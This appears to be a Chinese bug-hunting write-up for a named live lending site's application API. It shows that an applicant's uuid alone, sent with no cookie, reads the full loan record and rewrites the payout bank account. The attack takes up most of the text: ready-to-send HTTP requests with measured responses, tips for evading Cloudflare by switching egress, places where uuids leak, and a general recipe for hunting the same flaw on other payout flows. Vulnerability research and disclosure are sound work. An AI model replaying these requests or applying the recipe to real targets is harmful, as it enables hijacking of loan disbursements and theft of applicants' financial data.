# debt.money.com ExtApplyV2：申请人 uuid 即唯一授权键 → 零 Cookie 改写放款银行账户

## 0. 一句话
`?cmd=ExtApply / ExtApplyV2` 的对象级授权只校验请求体里的申请 `uuid`，
不校验会话、不校验 Cookie、不校验 Origin：
**任意零会话客户端拿到 uuid 就能读全档案、改放款银行名/路由号/账号。**
SCSSESSIONID 只对「`i_sid` + `email`」这条无 uuid 的查找路径生效，可被带 uuid 的请求整体绕过。

## 1. 前置条件
1. 目标站匿名可访问（`https://debt.money.com/`），无需注册/登录。
2. 已知一个**已存在贷款申请**的 uuid。
   - 自建一条假申请即可复现（本文步骤 1），真实场景下 uuid 就是申请人的对象标识；
   - 任何泄露 uuid 的通道（下单回显、跳转 URL、客服工单、埋点、邮件链接、referer）都等于直接拿到该申请的资金账户写权限。
3. 请求节奏：≥3s/发、串行；站点前有**间歇性 Cloudflare managed challenge**，遇挑战退避或换出口。

## 2. 复现步骤

### 步骤 1 · 自建记录，取对象 uuid
```http
POST /?cmd=ExtApplyV2&skipscs=1&skipapi=1&skipip=1 HTTP/2
Host: debt.money.com
Content-Type: application/json
Origin: https://debt.money.com
Cookie: SCSSESSIONID=<SID_A>

{"actionType":"submit","fname":"Zz","lname":"Probe","email":"probe.1@example.com",
 "loanreqamt":2500,"haddress1":"2 Main St","hpostal":"10001","hcity":"New York","hstate":"NY",
 "hmonthsat":24,"ishowner":"no","licn":"D1599601","licst":"NY","contod":"1","dob":"1990-01-01",
 "ssn":"123456789","priincsrc":"1","isactmil":"no","ename":"Acme Corp","emonthsat":12,
 "payfreq":"2","netim":3000,"paynext":"2026-12-01","phhm":"2125550942","phwrk":"2125550943",
 "bname":"Zz Test Bank","baba":"111000025","bacc":"44446666","isdd":"yes","bmonthsat":12,
 "bacctype":"1","crscore":700,"loanreason":"debt","adstep":2,"i_sid":1458,"i_clid":1}
```
回显（实测 200 / 696B）：
```json
{"code":200,"message":"ok","uuid":"<UUID>","applicantStatus":1}
```

### 步骤 2 · 阴性对照：换全新 SID 走 email 路径 → 读不到
```http
GET /?cmd=ExtApply&i_sid=1458&email=probe.1@example.com HTTP/2
Host: debt.money.com
Cookie: SCSSESSIONID=<SID_B>          （全新、从未使用）
```
实测 `200 / 24B`：
```json
{"code":"","message":""}
```
与「未知 email」基线逐字节相同 → 证明**这条路径确实按 SCSSESSIONID 绑定**。
（说明服务端不是完全没鉴权，而是鉴权键选错了。）

### 步骤 3 · 同一全新 SID 加 uuid → 读到别人的完整档案
```http
GET /?cmd=ExtApply&i_sid=1458&uuid=<UUID> HTTP/2
Host: debt.money.com
Cookie: SCSSESSIONID=<SID_B>
```
实测 `200 / 3514B`：
```json
{"code":200,"message":"ok","applicantId":746078065,
 "requestData":{"uuid":"<UUID>","fname":"Zz","bname":"Zz Test Bank",
                "baba":"111000025","bacc":"****6666","loanreqamt":"2500.00"}}
```
→ 会话绑定被 uuid 完全绕过。

### 步骤 4 · 零 Cookie 写入（核心）
```http
POST /?cmd=ExtApplyV2&skipscs=1&skipapi=1&skipip=1 HTTP/2
Host: debt.money.com
Content-Type: application/json
Origin: https://debt.money.com
（不带任何 Cookie 头）

{"actionType":"update","uuid":"<UUID>","bname":"ATK Bank",
 "baba":"021000021","bacc":"9998881666","bacctype":"1"}
```
实测 `200 / 752B`：
```json
{"code":200,"message":"ok","applicantStatus":1,"uuid":"<UUID>"}
```

### 步骤 5 · 属主会话回读，确认落地
```http
GET /?cmd=ExtApply&i_sid=1458&email=probe.1@example.com HTTP/2
Host: debt.money.com
Cookie: SCSSESSIONID=<SID_A>            （记录属主会话）
```
实测 `200 / 3536B`，requestData 变为：
`bname="ATK Bank" / baba="021000021" / bacc="****1666"`（原 `Zz Test Bank / 111000025 / ****6666`）。

### 步骤 6 · 证伪对照（必做）
零 Cookie + 随机 uuid：
```json
{"actionType":"update","uuid":"11111111-2222-3333-4444-555555555555", "...": "..."}
```
实测 `200 / 766B`：
```json
{"code":400,"message":"Site is undefined","uuid":"11111111-2222-3333-4444-555555555555"}
```
→ 服务端按**真实 uuid 解析目标对象**，不是无差别写入、也不是把请求当成新建。
真 uuid 200、假 uuid 400，这一对是"确实命中了指定对象"的最强判据。

## 3. 判据清单
1. 零 Cookie（或全新 SID）+ 目标 uuid 的 `update` → `200 {"code":200,"message":"ok"}`；
2. 回读（属主会话或另一全新会话 + uuid）显示 `bname/baba/bacc` 已变；
3. 随机 uuid 对照必须失败（`Site is undefined` 或等价），否则你打的不是这个原语；
4. 无 uuid / 仅 email 的路径必须读不到（24B 空体），否则说明整站裸奔（另立条目）。

## 4. 与既有条目的关系（重要，不要混用）
| 场景 | 行为 | 结论 |
|---|---|---|
| 无 Cookie / 全新 SID + **真 uuid** | 200 写入/读取 | uuid 即唯一授权键（本条） |
| 无 Cookie / 全新 SID + **无 uuid** 或假 uuid | 24B 空体 / `Site is undefined` | 无会话且无 uuid 时不可达 |
| **会话内有记录** + 无 uuid/任意 uuid | 200，按会话绑定写，客户端 uuid 被忽略 | 已有条目 614 §4.3 的结论（CSRF 链场景） |

即：**有会话时会话优先，无会话时 uuid 是唯一凭据**。两条结论前提不同，都成立；
不要用 614 的"uuid 无关"去否定本条的零 Cookie 写入，也不要用本条的零 Cookie 写入
去推断跨站 CSRF 不需要凭证 —— 跨站浏览器请求天然带受害者 cookie，走的是会话路径。

## 5. 影响与利用面
- 对象级授权缺失 + 资金字段可写 = 任何拿到 uuid 的通道都直接等于**放款账户劫持**；
- 无需会话、无需受害者交互、无需 CSRF token，纯服务端到服务端即可完成；
- 典型泄露 uuid 的地方：确认页/邮件链接、前端状态（localStorage/sessionStorage）、
  分享/推荐参数、客服工单附件、埋点上报、第三方落地页回传、`?uuid=` 直接出现在 URL。
- 该写接口同时接受 `text/plain`（服务端不校验 Content-Type），跨源简单请求也能打。

## 6. 失败时的常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 一切请求都回 24B `{"code":"","message":""}` | 没带 uuid，落到了 email 会话路径 | 加 `uuid=<真实 uuid>` |
| `Site is undefined` | uuid 不存在/格式不对/已删除 | 换真实存在的 uuid；不要拿随机值当阴性结论以外的依据 |
| 403 / HTML 质询页 | Cloudflare managed challenge | 退避、降速到 ≥3s、更换出口 |
| update 回 200 但回读没变 | 回读用了别的 email/i_sid；或字段名不对 | 用属主会话按 `i_sid+email` 回读；字段名 `bname/baba/bacc/bacctype` |
| `ssn` 等字段校验失败 | submit 被服务端做格式校验 | 用合法格式假数据（9 位 SSN、有效邮编/州）；只填 minimally 必需字段 |

## 7. 收尾纪律
- 全程只用**自建假申请 + 自建 SID**，不要改真实申请人的账户；
- 改完必须回读确认字段已变，然后**改回原值**并用初始控制读的 md5 比对（本例 `fdb14ee49fe7`）；
- 不发起实际划款、不触碰真实资金链路；
- 单目标请求数少、间隔 ≥3s，避免触发风控。

## 8. 同类目标通用找法
1. 找资金类漏斗的 `update/save/modify` 动作（放款账户、提现卡、收款地址）；
2. 先用自建记录拿到自己对象标识（uuid/id/token），再**丢掉所有 Cookie** 重放同一请求：
   - 仍 200 且写入生效 → 以对象标识为唯一授权键（本条）；
   - 回 401/空体 → 再看换新会话后是否仍按会话绑定（可能是 614 那类 CSRF 场景）；
3. 一定要做「真标识 200 / 假标识 400」的对象解析对照，避免把"任何请求都返回 ok"的假成功写进报告。
